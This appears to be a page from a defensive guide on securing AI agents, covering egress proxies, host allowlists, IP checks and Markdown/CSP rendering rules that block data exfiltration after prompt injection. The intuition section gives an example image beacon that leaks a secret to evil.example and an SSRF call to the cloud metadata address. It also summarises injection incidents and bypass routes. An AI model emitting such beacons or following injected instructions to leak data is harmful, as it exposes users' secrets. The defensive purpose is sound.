<!-- asp:meta id=K18 level=201 status=reviewed last_reviewed=2026-11 template=technique -->
# Egress allowlists, DNS filtering & URL rendering policies

> **ASP-K18** · 🟡 201 · Family: network · Maturity: ✅ production · Status: ✅ Reviewed · Last reviewed: 2026-11

## The intuition

**Indirect prompt injection wins only if stolen data has somewhere to go (`T04`, `A05`).** Because LLMs encode secrets neatly into query strings (`![x](https://evil.example/leak?d=SECRET)`), webhook JSON, or `fetch_url("http://169.254.169.254/...")` SSRF calls (`L03`, `L07`), **controlling outbound traffic at the network boundary (`egress proxy`) AND inside chat UI renderers (`CSP / Markdown policy`)** cuts off exfiltration even when the model is completely compromised (`B01`, `B11`).

## The picture

```mermaid
flowchart LR
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329

    Out["🟥 Outbound Request / Image URL<br/>from Agent OR Markdown UI"]:::untrusted --> L1{"🟨 Layer 1: UI Render Gate (K21)<br/>• Strip / proxy external img & unfurl<br/>• Strict active CSP allowlist"}:::control
    L1 --> L2{"🟨 Layer 2: Network Egress Proxy (L07)<br/>• Resolve DNS -> reject private / IMDS IP<br/>• Deny-by-default host allowlist<br/>• Disable HTTP redirects · block DNS leaks"}:::control
    L2 -->|"Approved global host"| OK["🟩 Allowed Vendor / Docs Host"]:::trusted
    L2 -->|"169.254.169.254 / evil.example / DNS tunnel"| Drop["🛑 Blocked Egress"]:::untrusted
    linkStyle 2 stroke:#1a7f37,stroke-width:2px
    linkStyle 3 stroke:#cf222e,stroke-width:2px
```

Notice why **UI rendering (`K21`) and network egress proxies must work together**: `EchoLeak` (`B01`) and `ForcedLeak` (`B11`) leaked secrets **via the user's browser**, bypassing server firewalls completely when expired CSP hosts or proxy image URLs stayed allowlisted.

## How it works

1. **Enforce outbound filtering at Layer 3 / network namespace ([K17 · Sandboxing agents](K17-sandboxing.md)):** Never rely solely on environment variables like `HTTP_PROXY` / `HTTPS_PROXY` (tools and binaries ignore env proxies easily). Strip direct internet and raw UDP/DNS (`port 53`) inside agent network namespaces, routing traffic exclusively through an L3-enforced explicit HTTP/CONNECT egress proxy (`S01`, `S03`). In Kubernetes, note standard `NetworkPolicy` restricts **IP/CIDR blocks only**. Do **not** equate DNS-response-snooping **`Cilium toFQDNs` policies** with an explicit L7 egress proxy: `toFQDNs` relies on observed DNS answers and does not block hardcoded IP bypasses, DNS-over-HTTPS (DoH), or **shared CDN IP co-tenancy** (an attacker's endpoint hosted behind the same Cloudflare/Fastly IP as an allowlisted vendor). An explicit CONNECT/HTTP egress proxy that inspects `Host`/SNI + resolved IP with direct port-53 blocked is strictly stronger.
2. **Enforce scheme, host allowlist, resolved-IP checks, and socket-level IP pinning (`Lab L07`):** Before every `fetch_url` / webhook connect (`F14`, `K15`):
   - Allow only `http`/`https` (block `file://`, `gopher://`) and forbid `user@host` authority confusion.
   - Match exact normalized hostname (`trailing-dot normalization`, avoiding `Perplexity Comet B09` bypasses) against an explicit `ALLOWED_HOSTS` set.
   - Resolve DNS once right before connect and recursively unwrap `ip.ipv4_mapped`; verify `ip.is_global and not any([ip.is_multicast, ip.is_private, ip.is_loopback, ip.is_link_local, ip.is_reserved, ip.is_unspecified])`, **and** explicitly deny **`0.0.0.0/8`**, **CGNAT `100.64.0.0/10`** (which returned `is_global=True` prior to Python `3.11.9` / `3.12.4`, `CVE-2024-4032`), **multicast (`224.0.0.0/4`)**, and **NAT64 prefixes (`64:ff9b::/96`, `64:ff9b:1::/48`)** — remember `ipaddress.ip_address("224.0.0.1").is_global` and `ipaddress.ip_address("64:ff9b::169.254.169.254").is_global` both return `True` even in Python `3.12.7`!
   - **Connect to the pinned validated IP** via a custom socket/`urllib3`/`httpcore` resolver (standard `requests`/`httpx`/`urllib` re-resolve DNS on connect, re-opening the **DNS-rebinding TOCTOU race**) **and disable automatic HTTP `3xx` redirects**! Pair with cloud-level **IMDSv2 (hop limit 1)**, GCP `Metadata-Flavor: Google`, and Azure `Metadata: true` requirements.
3. **Lock down CSP & Markdown rendering (`B01`, `B11`, `Lab L03`):** Disable remote image auto-loading, link unfurling, and dynamic external URLs from LLM outputs (`K21`); audit CSP/Trusted URL hostnames continuously so `$5` expired domains cannot revive exfiltration channels (`ForcedLeak`, `B11`).

## What it stops — and what it doesn't

| Stops | Does not stop |
|---|---|
| Arbitrary webhook/HTTP exfiltration (`A05`), Markdown image beacons (`L03`), cloud IMDS & internal SSRF (`L07`), and browser DNS-tunnel leaks | Exfiltration abusing an **intentionally allowlisted external SaaS** already permitted for work (`e.g. posting secrets inside a public GitHub PR comment on github.com`, `B02`) |
| Expired-domain CSP bypasses (`ForcedLeak`) once stale domains are scrubbed | Exfiltration through **local authorized output channels** unless paired with Rule-of-Two taint locks (`D04`, `K13`) |

## Costs & trade-offs

- **Allowlist maintenance:** Legitimate web-browsing or SaaS integrations must register explicit approved domains; broad `*` wildcard allowlists (`"allow *.amazonaws.com"`) collapse protection because attackers also host buckets/proxies on major clouds (`B11`, `Azure Blob` bypasses).
- **Redirect & proxy latency:** Disabling HTTP redirects and resolving pinned IPs through a central proxy adds mild routing plumbing handled once in shared client libraries.

## Where it comes from

- **Classic origin:** Egress filtering (`FW` allowlists), SSRF defense (`F14`), Content Security Policy (`F15`).
- **Agentic incidents:** ChatGPT plugins / Bard / Slack AI (`A05`), `EchoLeak` (`B01`, `CVE-2025-32711`), `ForcedLeak` (`B11`), `AgentFlayer`, `Perplexity Comet` (`B09`), and `mcp-atlassian` unauth SSRF (`CVE-2026-27826`).

## Related techniques

- [A05 · Data exfiltration channels](../../04-attack-classes/A05-exfiltration-channels/README.md) · [K21 · Safe rendering](K21-safe-rendering.md) · [K15 · Argument guards](K15-argument-guards.md)
- **Break-and-Fix labs:** [L03 · Markdown image exfil](../../labs/L03-markdown-image-exfil/README.md) · [L07 · SSRF in a fetch tool](../../labs/L07-ssrf/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: K17 · Sandboxing agents](K17-sandboxing.md) · [📚 Part 7B](README.md) · [Next: K19 · Secret brokering & redaction ➡](K19-secret-brokering.md) · [🏠 Home](../../README.md)
<!-- END:NAV -->
